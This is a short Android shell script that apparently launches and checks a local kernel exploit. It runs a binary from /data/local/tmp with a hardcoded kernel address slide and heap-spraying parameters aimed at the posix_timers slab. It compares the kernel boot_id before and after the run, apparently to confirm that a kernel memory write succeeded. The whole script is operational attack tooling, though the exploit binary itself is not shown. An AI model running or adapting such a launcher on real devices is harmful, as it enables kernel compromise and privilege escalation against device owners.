#!/system/bin/sh
cd /data/local/tmp || exit 1
echo "== boot_id before =="
cat /proc/sys/kernel/random/boot_id
PTMX=1 timeout 200 ./t98260 --slide 0x2738880000 --target bootid --prefill 14000 --refill 116 --rcu 400 --pushers 29 >/data/local/tmp/o.log 2>&1
echo "rc=$?"
tail -22 /data/local/tmp/o.log
echo "== boot_id after =="
cat /proc/sys/kernel/random/boot_id
grep posix_timers /proc/slabinfo
